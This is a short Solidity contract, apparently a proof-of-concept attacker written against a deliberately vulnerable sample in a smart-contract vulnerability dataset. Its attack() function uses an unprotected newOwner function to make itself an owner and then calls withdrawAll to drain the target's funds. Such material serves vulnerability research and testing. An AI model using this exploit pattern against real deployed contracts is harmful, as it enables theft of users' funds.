pragma solidity ^0.4.24;

import "../dataset/access_control/multiowned_vulnerable.sol";

contract MultiOwnedAttacker {
    TestContract public target;

    constructor(address _target) public {
        target = TestContract(_target);
    }

    function attack() external {
        // Exploit the unprotected newOwner function to become an owner
        target.newOwner(address(this));
        // Now drain all funds
        target.withdrawAll();
    }

    function() payable {
    }
}
